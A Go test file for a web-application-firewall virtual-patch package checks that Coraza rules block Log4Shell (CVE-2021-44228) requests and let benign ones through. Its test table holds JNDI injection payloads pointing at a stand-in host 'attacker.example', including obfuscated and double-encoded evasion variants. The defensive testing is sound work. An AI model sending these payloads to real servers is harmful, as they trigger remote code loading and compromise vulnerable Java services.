package vpatch

import (
	"errors"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"testing"

	"github.com/corazawaf/coraza/v3"
)

// request is what the engine is shown: a request line, headers and a body.
type request struct {
	name    string
	method  string
	uri     string
	headers map[string]string
	body    string
}

// verdict runs the request phases of a real Coraza engine loaded with
// directives, and returns the status it interrupts with (0 for none) and the
// rule ids that matched.
func verdict(t *testing.T, directives string, r request) (int, []int) {
	t.Helper()
	engine, err := coraza.NewWAF(coraza.NewWAFConfig().WithDirectives(directives))
	if err != nil {
		t.Fatalf("load directives: %v\n%s", err, directives)
	}
	tx := engine.NewTransaction()
	defer func() { _ = tx.Close() }()
	method := r.method
	if method == "" {
		method = "GET"
	}
	tx.ProcessURI(r.uri, method, "HTTP/1.1")
	tx.AddRequestHeader("Host", "app.example.com")
	for k, v := range r.headers {
		tx.AddRequestHeader(k, v)
	}
	status := 0
	if it := tx.ProcessRequestHeaders(); it != nil {
		status = it.Status
	}
	if status == 0 && r.body != "" {
		if it, _, err := tx.WriteRequestBody([]byte(r.body)); err != nil {
			t.Fatalf("body: %v", err)
		} else if it != nil {
			status = it.Status
		}
	}
	if status == 0 {
		it, err := tx.ProcessRequestBody()
		if err != nil {
			t.Fatalf("process body: %v", err)
		}
		if it != nil {
			status = it.Status
		}
	}
	var ids []int
	for _, m := range tx.MatchedRules() {
		if id := m.Rule().ID(); id > rawBodyRuleID && id <= LastRuleID {
			ids = append(ids, id)
		}
	}
	return status, ids
}

// The catalog's exploit and benign requests, per CVE.
var catalogCases = map[string]struct {
	exploits []request
	benign   []request
}{
	"CVE-2021-44228": {
		exploits: []request{
			{name: "header", uri: "/", headers: map[string]string{"X-Api-Version": "${jndi:ldap://attacker.example/a}"}},
			{name: "user agent", uri: "/", headers: map[string]string{"User-Agent": "${jndi:rmi://attacker.example/a}"}},
			{name: "query", uri: "/search?q=" + url.QueryEscape("${jndi:dns://attacker.example/a}")},
			{name: "upper case", uri: "/", headers: map[string]string{"Referer": "${JNDI:LDAP://attacker.example/a}"}},
			{name: "nested lookups", uri: "/", headers: map[string]string{"X-Forwarded-For": "${${lower:j}${lower:n}di:ldap://attacker.example/a}"}},
			{name: "default-value lookups", uri: "/", headers: map[string]string{"X-Api-Version": "${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.example/a}"}},
			{name: "double url encoding", uri: "/?q=%2524%257Bjndi:ldap://attacker.example/a%257D"},
			{name: "cookie", uri: "/", headers: map[string]string{"Cookie": "session=${jndi:ldap://attacker.example/a}"}},
			{name: "form body", method: "POST", uri: "/login",
				headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
				body:    "user=" + url.QueryEscape("${jndi:ldap://attacker.example/a}") + "&pass=x"},
			{name: "json body", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"${jndi:ldap://attacker.example/a}"}`},
		},
		benign: []request{
			{name: "plain get", uri: "/index.html?page=2"},
			{name: "template-looking text", uri: "/?q=" + url.QueryEscape("cost is ${price} in $USD")},
			{name: "word jndi without a lookup", uri: "/docs/jndi-overview"},
			{name: "shell variable", uri: "/", headers: map[string]string{"X-Note": "${HOME}/bin"}},
			{name: "json body", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"Jane","tags":["a","b"]}`},
		},
	},
}

// Every catalog entry blocks its exploit requests and passes benign ones, in a
// real Coraza engine.
func TestCatalog_BlocksExploitPassesBenign(t *testing.T) {
	for _, cve := range CVEs() {
		c, ok := catalogCases[cve]
		if !ok {
			t.Errorf("%s has no test cases", cve)
			continue
		}
		directives, err := Directives(true, cve)
		if err != nil {
			t.Fatalf("%s: %v", cve, err)
		}
		for _, r := range c.exploits {
			if status, _ := verdict(t, directives, r); status != 403 {
				t.Errorf("%s exploit %q: status %d, want 403", cve, r.name, status)
			}
		}
		for _, r := range c.benign {
			if status, ids := verdict(t, directives, r); status != 0 || len(ids) != 0 {
				t.Errorf("%s benign %q: status %d, rules %v, want it to pass", cve, r.name, status, ids)
			}
		}
	}
	for cve := range catalogCases {
		if _, err := Lookup(cve); err != nil {
			t.Errorf("test cases for %s, which is not in the catalog", cve)
		}
	}
}

// Detecting records the match and lets the request through.
func TestDirectives_DetectOnly(t *testing.T) {
	directives, err := Directives(false, "CVE-2021-44228")
	if err != nil {
		t.Fatal(err)
	}
	exploit := catalogCases["CVE-2021-44228"].exploits[0]
	status, ids := verdict(t, directives, exploit)
	if status != 0 {
		t.Errorf("detecting interrupted with %d", status)
	}
	if len(ids) == 0 {
		t.Error("detecting recorded no match")
	}
}

// The handler loads nothing but the patch: no CRS, and the marker that tells
// it from a tenant WAF handler comes first.
func TestDirectives_Shape(t *testing.T) {
	d, err := Directives(true, "cve-2021-44228")
	if err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(d, Marker+"\n") {
		t.Errorf("directives do not start with the marker:\n%s", d)
	}
	if !IsPatch(d) || IsPatch("SecRuleEngine On") {
		t.Error("IsPatch does not tell patch directives from others")
	}
	for _, forbidden := range []string{"Include", "@owasp_crs", "@crs-setup"} {
		if strings.Contains(d, forbidden) {
			t.Errorf("directives load %q:\n%s", forbidden, d)
		}
	}
	for _, want := range []string{"SecRuleEngine On", "SecRequestBodyAccess On", "SecRequestBodyLimitAction ProcessPartial"} {
		if !strings.Contains(d, want) {
			t.Errorf("directives lack %q:\n%s", want, d)
		}
	}
	again, _ := Directives(true, "CVE-2021-44228", "CVE-2021-44228")
	if again != d {
		t.Error("the same patches give different directives")
	}
	if _, err := Directives(true); err == nil {
		t.Error("directives with no CVE")
	}
}

var ruleID = regexp.MustCompile(`id:(\d+)`)

// Rule ids are unique across the catalog and inside the reserved range.
func TestCatalog_RuleIDs(t *testing.T) {
	seen := map[int]string{}
	for _, cve := range CVEs() {
		e, err := Lookup(cve)
		if err != nil {
			t.Fatal(err)
		}
		matches := ruleID.FindAllStringSubmatch(e.Rules, -1)
		if len(matches) == 0 {
			t.Errorf("%s has no rule ids", cve)
		}
		for _, m := range matches {
			id, _ := strconv.Atoi(m[1])
			if id < FirstRuleID || id > LastRuleID {
				t.Errorf("%s: rule id %d outside %d-%d", cve, id, FirstRuleID, LastRuleID)
			}
			if other, dup := seen[id]; dup {
				t.Errorf("rule id %d in %s and %s", id, other, cve)
			}
			seen[id] = cve
		}
	}
}

func TestLookup_Unknown(t *testing.T) {
	for _, cve := range []string{"CVE-1999-0001", "", "not a cve"} {
		if _, err := Lookup(cve); !errors.Is(err, ErrNoPatch) {
			t.Errorf("Lookup(%q) = %v, want ErrNoPatch", cve, err)
		}
		if _, err := Directives(true, cve); !errors.Is(err, ErrNoPatch) {
			t.Errorf("Directives(%q) = %v, want ErrNoPatch", cve, err)
		}
	}
	if e, err := Lookup(" cve-2021-44228 "); err != nil || e.CVE != "CVE-2021-44228" {
		t.Errorf("Lookup normalizes the id: %+v, %v", e, err)
	}
}
